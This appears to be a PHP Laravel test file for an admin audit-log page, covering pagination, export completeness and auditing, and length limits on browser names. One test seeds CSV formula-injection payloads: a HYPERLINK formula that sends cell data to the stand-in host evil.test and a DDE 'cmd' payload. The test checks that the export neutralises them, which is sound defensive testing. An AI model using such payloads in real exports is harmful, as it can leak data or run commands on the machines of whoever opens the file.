<?php

namespace Tests\Feature\Security;

use App\Livewire\Admin\AuditLogsComponent;
use App\Models\AuditLog;
use App\Models\User;
use Illuminate\Support\Facades\DB;
use Livewire\Livewire;
use Tests\DatabaseTestCase;

class AuditLogTest extends DatabaseTestCase
{
    private User $admin;

    protected function setUp(): void
    {
        parent::setUp();

        $this->admin = $this->createAdmin();
        $this->signInAs($this->admin);
    }

    public function test_the_page_shows_every_entry_once(): void
    {
        // Many things happen in the same second, for example during an attack.
        $this->write(range(1, 150));

        $page = Livewire::test(AuditLogsComponent::class)->set('eventTypeFilter', 'probe');
        $shown = array_merge(...array_map(
            fn ($number) => $page->call('gotoPage', $number)->viewData('auditLogs')->pluck('action')->all(),
            range(1, 8)
        ));

        $this->assertSame([], array_values(array_diff(range(1, 150), $shown)));
    }

    public function test_the_export_is_audited_and_contains_every_entry_once(): void
    {
        $this->write(range(1, 600));

        // While the file is being sent, new entries arrive.
        $arrived = false;
        AuditLog::retrieved(function () use (&$arrived) {
            if (! $arrived) {
                $arrived = true;
                $this->write(range(601, 610));
            }
        });

        $ids = array_column($this->export(), 0);

        $this->assertCount(600, $ids);
        $this->assertCount(600, array_unique($ids));
        $entry = AuditLog::where('event_type', 'audit_logs_exported')->sole();
        $this->assertSame([$this->admin->id, 600], [$entry->user_id, $entry->details['exported_count']]);
    }

    public function test_the_export_contains_no_formulas(): void
    {
        $this->write([1], '=HYPERLINK("https://evil.test?"&A1,"Open")', "+cmd|' /C calc'!A0");
        // In many countries a semicolon separates the cells.
        $this->write([2], 'Unknown client;=1+1', 'Browser "; "@SUM(1)');

        [$second, $first] = $this->export();

        $this->assertSame(["'=HYPERLINK(\"https://evil.test?\"&A1,\"Open\")", "'+cmd|' /C calc'!A0"], [$first[2], $first[5]]);
        $this->assertSame(["Unknown client;'=1+1", "Browser \"; \"'@SUM(1)"], [$second[2], $second[5]]);
    }

    public function test_a_visitor_cannot_fill_the_log_with_a_long_browser_name(): void
    {
        $this->post('/auth/login', ['login' => 'somebody', 'password' => 'wrong'], ['User-Agent' => str_repeat('Mozilla ', 750)]);

        $this->assertSame(500, mb_strlen(AuditLog::where('action', 'user_login_failed')->sole()->user_agent));
    }

    /** @param list<int> $numbers */
    private function write(array $numbers, string $description = 'Test', string $browser = 'Browser'): void
    {
        DB::table('cas_audit.audit_logs')->insert(array_map(fn ($number) => [
            'event_type' => 'probe',
            'action' => $number,
            'description' => $description,
            'user_agent' => $browser,
            'created_at' => '2026-01-01 00:00:00',
        ], $numbers));
    }

    /** @return list<list<string>> The lines of the CSV file without the header. */
    private function export(): array
    {
        $csv = $this->get('/api/audit-logs/export?event_type=probe')->assertOk()->streamedContent();
        $lines = array_map(fn ($line) => str_getcsv($line, escape: ''), explode("\n", trim($csv)));

        return array_slice($lines, 1);
    }
}
